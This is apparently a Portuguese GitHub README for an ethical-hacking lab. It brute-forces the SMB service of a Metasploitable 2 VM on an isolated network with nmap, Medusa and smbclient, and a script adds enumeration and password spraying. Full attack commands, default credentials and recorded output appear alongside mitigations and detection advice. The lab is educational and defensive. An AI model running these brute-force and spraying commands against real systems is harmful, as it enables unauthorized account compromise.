<div align="center">

<img src="assets/banner.svg" alt="Força Bruta no SMB — Medusa + Kali Linux contra Metasploitable 2, em rede isolada" width="100%">

![Kali Linux](https://img.shields.io/badge/Kali_Linux-151517?style=for-the-badge&logo=kalilinux&logoColor=white)
![Bash](https://img.shields.io/badge/Bash-151517?style=for-the-badge&logo=gnubash&logoColor=white)
![VirtualBox](https://img.shields.io/badge/VirtualBox-151517?style=for-the-badge&logo=virtualbox&logoColor=white)
![Ambiente](https://img.shields.io/badge/ambiente-isolado-c9ccd1?style=for-the-badge&labelColor=151517)

</div>

# Simulando um Ataque de Força Bruta de Senhas com Medusa e Kali Linux

Laboratório de Ethical Hacking: ataque de **força bruta** controlado contra o
protocolo **SMB** de uma máquina intencionalmente vulnerável (Metasploitable 2),
usando o **Medusa** no **Kali Linux**.

> ⚠️ **Uso autorizado somente.** Todo o laboratório foi executado em ambiente
> isolado (rede *host-only*), contra uma VM de propósito vulnerável e de minha
> propriedade. Aplicar estas técnicas contra sistemas de terceiros sem permissão
> é crime (Art. 154-A do Código Penal).

<img src="assets/demo.svg" alt="Demonstração do laboratório: nmap encontra SMB, Medusa quebra a senha fraca e smbclient confirma o acesso" width="100%">

<sub>Comandos e resultados registrados durante a execução do laboratório (detalhes nas etapas abaixo).</sub>

---

## 🎯 Objetivo

Compreender, na prática, a lógica de "tentativa e erro" usada para comprometer
credenciais fracas em serviços mal configurados, e por que o domínio de
ferramentas clássicas continua essencial mesmo na era do MFA.

## 🧪 Ambiente

| Componente        | Descrição                                            |
|-------------------|------------------------------------------------------|
| Hipervisor        | Oracle VirtualBox                                    |
| Máquina de ataque | Kali Linux                                           |
| Alvo              | Metasploitable 2 (Linux, Samba 3.0.20)               |
| Rede              | *Host-only* isolada — `192.168.56.0/24` (DHCP)       |
| Ferramentas       | `nmap`, `medusa`, `smbclient` (e `enum4linux` no script) |

- Kali: adaptador NAT (internet) + adaptador Host-Only (laboratório)
- Metasploitable: adaptador Host-Only
- Credenciais padrão do alvo: `msfadmin:msfadmin`

## 🗺️ Cadeia do ataque

```mermaid
flowchart LR
    A[Wordlists<br>usuários × senhas] --> B[nmap<br>descobre SMB 139/445]
    B --> C[Medusa smbnt<br>força bruta]
    C --> D[smbclient<br>valida o acesso]
    D --> E[enum4linux<br>enumeração]
    E --> F[Password spraying<br>1 senha × N usuários]
```

---

## 🔧 Etapas executadas

### 1. Criação das wordlists

Listas de usuários e senhas comuns para alimentar o ataque (versão curta usada
na execução manual; o repositório traz listas maiores em `usuarios.txt` e `senhas.txt`):

```bash
printf 'msfadmin\nroot\nadmin\nuser\nservice\npostgres\n' > u.txt
printf 'msfadmin\npassword\n123456\nroot\nadmin\nservice\n' > s.txt
```

### 2. Descoberta do alvo (nmap)

Varredura da rede host-only procurando hosts com SMB (portas 139/445) abertas:

```bash
nmap -p 139,445 --open 192.168.56.0/24
```

**Resultado:** alvo identificado em **`192.168.56.102`** com as portas
`139/tcp (netbios-ssn)` e `445/tcp (microsoft-ds)` abertas.

### 3. Força bruta no SMB (Medusa)

Teste de todas as combinações usuário × senha no módulo `smbnt`:

```bash
medusa -h 192.168.56.102 -U u.txt -P s.txt -M smbnt
```

**Resultado:**

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin
Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

| Flag | Significado                 |
|------|-----------------------------|
| `-h` | host alvo                   |
| `-U` | arquivo de usuários         |
| `-P` | arquivo de senhas           |
| `-M` | módulo do serviço (`smbnt`) |

### 4. Validação do acesso (smbclient)

Confirmação de que a credencial quebrada realmente funciona:

```bash
smbclient -L //192.168.56.102/ -U msfadmin%msfadmin
```

**Resultado:** autenticação bem-sucedida e listagem dos compartilhamentos
(`tmp`, `opt`, `msfadmin`, `ADMIN$`, `IPC$`...), confirmando o comprometimento.

---

## ▶️ Rodando o script automatizado

O `lab_bruteforce.sh` executa a cadeia completa (etapas acima + enumeração e
password spraying) e salva cada saída em arquivo. Antes de começar, ele pede
que você digite `SIM` para confirmar que o IP é a **sua** VM de laboratório.

```bash
chmod +x lab_bruteforce.sh
./lab_bruteforce.sh 192.168.56.102     # IP do SEU Metasploitable 2
```

Opções por variável de ambiente:

| Variável | Padrão | Para quê |
|---|---|---|
| `USUARIOS` | `usuarios.txt` | wordlist de usuários |
| `SENHAS` | `senhas.txt` | wordlist de senhas |
| `THREADS` | `4` | tentativas em paralelo no Medusa |
| `SENHA_SPRAY` | `msfadmin` | senha testada no password spraying |

Arquivos gerados: `nmap_resultado.txt`, `medusa_smb.txt`,
`credenciais_encontradas.txt`, `smb_shares.txt`, `enum4linux.txt` e `medusa_spray.txt`.

---

## 📊 Conclusão

O ataque foi bem-sucedido em segundos porque o alvo combinava **senha fraca**
(`msfadmin/msfadmin`) com **SMB mal configurado**. Isso demonstra, na prática,
o impacto de credenciais corporativas vulneráveis.

### Força bruta × password spraying

| | Força bruta | Password spraying |
|---|---|---|
| Como funciona | muitas senhas contra cada usuário | uma senha comum contra muitos usuários |
| Bloqueio de conta | dispara rápido | tende a escapar |
| Como detectar | muitas falhas no mesmo usuário | falhas espalhadas vindas da mesma origem |

### Mitigações

| Fraqueza explorada | Defesa |
|---|---|
| Senha fraca/padrão | **Senhas fortes** e únicas; trocar credenciais padrão |
| Só senha como fator | **MFA** (Múltiplo Fator de Autenticação) |
| Tentativas ilimitadas | **Bloqueio de conta** após N tentativas |
| Conta com acesso a `ADMIN$` | **Mínimo privilégio** |
| Ataque passou despercebido | **Monitoramento** e alertas de tentativas de login (veja o [Analisador de Logs](https://github.com/gabyvncx/analisador-de-logs)) |
| SMB exposto | Restringir/desativar SMB onde não é necessário e manter o Samba atualizado |

### Limitações do Medusa

Ferramentas de força bruta geram muito "ruído" (tráfego/logs), disparam
bloqueios de conta e são ineficazes contra senhas fortes + MFA — por isso são
mais úteis em auditorias de ambientes legados e mal configurados.

## 🧠 Conceitos praticados

- Montagem de laboratório isolado com VirtualBox (rede *host-only*)
- Reconhecimento de rede e serviços com **nmap**
- Ataque de força bruta e **password spraying** com **Medusa**
- Validação e enumeração de compartilhamentos **SMB**
- Automação da cadeia em **Bash**, com confirmação de autorização antes de rodar
- Relação entre ataque e defesa: cada fraqueza explorada tem uma mitigação

---

## 📁 Arquivos

- `lab_bruteforce.sh` — script que automatiza a cadeia completa do laboratório
- `usuarios.txt` / `senhas.txt` — wordlists de exemplo

<div align="center">

Feito por **[Gabrielly Venâncio](https://github.com/gabyvncx)** · [Portfólio](https://gabyvncx.github.io/portfolio/) · [LinkedIn](https://www.linkedin.com/in/gabrielly-venâncio-078b01356)

</div>
